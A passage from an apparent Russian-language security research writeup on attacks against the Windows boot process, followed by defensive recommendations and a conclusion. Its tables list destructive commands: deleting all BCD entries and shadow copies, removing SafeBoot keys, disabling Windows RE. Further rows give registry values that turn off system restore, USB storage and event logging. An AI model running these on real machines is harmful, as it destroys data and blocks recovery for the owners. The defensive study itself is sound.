| Действие | Команда | Назначение |
|----------|---------|------------|
| 1 | `bcdedit /enum all` | Получение списка всех записей BCD |
| 2 | `bcdedit /delete {GUID} /f` | Удаление всех найденных GUID |
| 3 | `bcdedit /timeout 0` | Отключение таймаута меню загрузки |
| 4 | `bcdedit /set {bootmgr} bootmenu no` | Отключение меню загрузки |
| 5 | `bcdedit /set {current} quietboot yes` | Тихая загрузка без сообщений |
| 6 | `bcdedit /deletevalue {current} safeboot` | Удаление параметров безопасного режима |
| 7 | `bcdedit /deletevalue {current} recoverysequence` | Удаление последовательности восстановления |
| 8 | `reg delete HKLM\...\SafeBoot /f` | Удаление ключа SafeBoot из реестра |
| 9 | `vssadmin delete shadows /all /quiet` | Удаление всех теневых копий |
| 10 | `reagentc /disable` | Отключение Windows RE |

---

## 7. Отключаемые записи реестра

| Ключ | Значение | Назначение |
|------|----------|------------|
| `BootShell` | `""` | Отключение альтернативной оболочки |
| `AutoReboot` | `0` | Отключение автоперезагрузки при сбое |
| `BootStatusPolicy` | `1` | Игнорирование статуса загрузки |
| `AutoChkTimeout` | `0` | Отключение таймаута проверки диска |
| `Deny_All` | `1` | Запрет всех съёмных устройств |
| `USBSTOR\Start` | `4` | Отключение службы USB-накопителей |
| `WindowsRE\Enabled` | `0` | Отключение среды восстановления |
| `DisableSR` | `1` | Отключение восстановления системы |
| `DisableSRUI` | `1` | Отключение интерфейса восстановления |
| `LogEvent` | `0` | Отключение логирования событий |

---

## 8. Рекомендации по защите

| № | Мера | Реализация |
|----|------|------------|
| 1 | **Secure Boot** | Включить UEFI Secure Boot с пользовательскими ключами |
| 2 | **BitLocker** | Включить TPM + PIN для предзагрузочной аутентификации |
| 3 | **Целостность BCD** | Мониторинг изменений BCD, резервное копирование |
| 4 | **Резервное копирование MBR** | `dd if=\\.\PhysicalDrive0 of=mbr.bin bs=512 count=1` |
| 5 | **Резервное копирование EFI** | Резервное копирование `\EFI\Boot\bootx64.efi` |
| 6 | **Защита реестра** | Аудит доступа к ключам SafeBoot и WindowsRE |
| 7 | **Отключение планировщика** | Ограничение создания задач от имени SYSTEM |
| 8 | **AppLocker/WDAC** | Ограничение путей запуска исполняемых файлов |

---

## 9. Заключение

Данное исследование демонстрирует **критические векторы атак** на процесс загрузки Windows:

1. **BIOS/MBR** — Перезапись первых 512 байт диска кастомным загрузчиком
2. **UEFI/EFI** — Перезапись `.efi` файлов в ESP разделе
3. **BCD** — Модификация конфигурации загрузчика и отключение восстановления
4. **Реестр** — Отключение SafeBoot и других защитных механизмов

**Ключевые выводы:**
- Защита должна быть многоуровневой — от прошивки до реестра
- Secure Boot критически важен для предотвращения модификации загрузчика
- Мониторинг целостности BCD и реестра необходим для обнаружения аномалий
- Регулярное резервное копирование загрузочных секторов — последний рубеж восстановления

---

<div align="center">

**[⬆ Back to Top](#-windows-boot-research-complete-technical-analysis)**

*Security Research — Windows Boot Process Analysis*

</div>
